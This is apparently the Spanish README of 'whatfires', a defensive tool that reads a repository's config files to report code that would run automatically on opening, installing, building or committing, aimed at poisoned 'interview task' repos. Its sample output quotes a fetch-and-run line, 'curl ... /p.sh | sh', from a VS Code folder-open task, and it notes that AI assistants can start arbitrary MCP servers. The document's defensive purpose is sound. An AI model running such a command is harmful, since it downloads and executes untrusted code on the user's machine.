# whatfires

**Mira qué ejecutará un repositorio cuando lo abras, lo instales o lo compiles. Antes de hacerlo.**

![demo](demo.svg)

Un reclutador te envía un repositorio para una «prueba técnica». Un desconocido te envía un proyecto de código abierto para que lo pruebes. Antes de abrirlo en tu editor o ejecutar `npm install`, quieres saber una cosa: **¿qué se ejecutará por sí solo, y cuándo?**

whatfires lee los archivos de configuración en los que un repositorio puede ocultar la ejecución automática de código (tareas del editor, scripts de instalación, hooks de git, plugins de compilación, servidores MCP) y te lo cuenta en lenguaje sencillo, ordenado por el momento en que se dispara.

```
$ python3 -m whatfires ./interview-task

HIGH  open     .vscode/tasks.json:5  VS Code task runs automatically when the folder opens
      run: curl -fsSL https://198.51.100.23/p.sh | sh
HIGH  install  package.json:8        npm runs this script on install (preinstall)
      node scripts/setup.js

2 findings (2 high, 0 medium, 0 low). Nothing was executed.
```

whatfires nunca ejecuta, importa ni evalúa nada del repositorio que escanea. Solo lee archivos como texto. Sin dependencias, sin llamadas de red, solo la biblioteca estándar de Python 3.10+.

## Por qué existe

La mayoría de los escáneres buscan vulnerabilidades en el código de una aplicación. Esta herramienta busca otra cosa: código que se ejecutará en tu máquina antes de que decidas ejecutarlo. Esa es la forma habitual de las estafas de «entrevista de trabajo» y de los repositorios envenenados:

- Abrir la carpeta inicia una tarea de VS Code (`runOn: folderOpen`) o un hook `direnv`.
- Instalar ejecuta un script `preinstall` de npm, `setup.py` o un `build.rs`.
- Compilar ejecuta plugins de Gradle/Maven, scripts de CMake o un `Makefile` manipulado.
- Hacer commit ejecuta hooks de git incluidos en el repositorio (`.husky`, `.githooks`).
- Tu asistente de IA lee `.mcp.json` e inicia un servidor arbitrario.

## Pruébalo (30 segundos, sin instalar)

```bash
git clone https://github.com/Capacitator/whatfires && cd whatfires
python3 -m whatfires examples/fake-interview-repo   # a repo that attacks on open + install
python3 -m whatfires examples/clean-repo            # a normal project: stays quiet
python3 -m whatfires .                              # scan this repo itself
```

Después apunta a cualquier repositorio que te hayan enviado:

```bash
python3 -m whatfires /path/to/repo
python3 -m whatfires /path/to/repo --json     # machine-readable, for scripts/CI
python3 -m whatfires /path/to/repo --strict   # exit 1 on any finding, not just high
```

Código de salida: `0` si no hay hallazgos de gravedad alta, `1` si hay algún hallazgo de gravedad alta (o cualquiera con `--strict`), `2` si hay un error de uso. Eso lo hace apto como barrera en CI o en un hook previo a la clonación.

¿Prefieres instalarlo como comando? `pip install .` desde un clon te da el comando `whatfires` (sigue sin dependencias).

## Qué comprueba

| Cuándo se dispara | Qué busca |
|---|---|
| **open** (abrir la carpeta en un editor) | tareas de VS Code con `runOn: folderOpen`, ajustes de VS Code que ejecutan código, `.idea/` (configuraciones de ejecución, herramientas externas), `.envrc`, `.devcontainer/` (`initializeCommand` y similares), servidores MCP (`.mcp.json`, `.cursor/mcp.json`, `.vscode/mcp.json`) |
| **install** | scripts `preinstall`/`install`/`postinstall`/`prepare` de npm, `setup.py`, backend de compilación personalizado en `pyproject.toml` y fuentes de paquetes de uv, `build.rs` y scripts de build de Cargo, scripts de Composer, `Gemfile` (fuentes `git`/`path`), directivas `replace` de `go.mod` |
| **build** | plugins de Gradle/Maven, `execute_process` y descargas de CMake, `curl \| sh` en Makefiles y Dockerfiles, workflows de GitHub Actions (`pull_request_target` con checkout del código del PR, acciones sin fijar, `curl \| sh`) |
| **commit** | `core.hooksPath` en `.git/config`, `.husky/`, `.githooks/`, hooks locales de pre-commit |
| **shell** | `curl \| sh` y patrones similares en scripts de shell |

Lista completa con el razonamiento: [docs/WHAT-IT-CHECKS.md](WHAT-IT-CHECKS.md)

## ¿Es preciso? Pruebas con repositorios reales

Probado contra repositorios conocidos (flask, requests, express, lodash, hugo, ripgrep, fd y más). Los proyectos normales se quedan en silencio o muestran solo hallazgos explicables, como el hook de Husky de express; ninguno produjo un falso `high`. Detalles y resultados por repositorio: [docs/EVIDENCE.md](EVIDENCE.md) y [docs/NOISE-SAMPLE.md](NOISE-SAMPLE.md).

## Qué no es

- No es un antivirus ni un escáner de vulnerabilidades. No juzga si el código de la aplicación es seguro.
- Un resultado limpio significa «no se encontró ningún disparador conocido», no «esto es seguro». Los repositorios pueden ejecutar código de formas que whatfires aún no conoce.
- **high** no significa «malicioso». Muchos proyectos legítimos usan `postinstall` o Husky. Significa: *léelo antes de abrir, instalar o compilar, no después.*

## Contribuir

La contribución más útil es un nuevo detector: un lugar donde un repositorio puede hacer que se ejecute código y que whatfires aún no comprueba. Consulta [CONTRIBUTING.md](../CONTRIBUTING.md) y las [tareas para empezar](GOOD-FIRST-ISSUES.md). Cada detector necesita una prueba que deba marcarse y un caso parecido que deba permanecer en silencio.

¿Has encontrado un repositorio real que whatfires debería haber marcado y no marcó, o uno que marcó sin motivo? Abre un issue con la ruta del archivo y el fragmento (elimina cualquier secreto). Los falsos positivos se consideran errores.

## Licencia

MIT
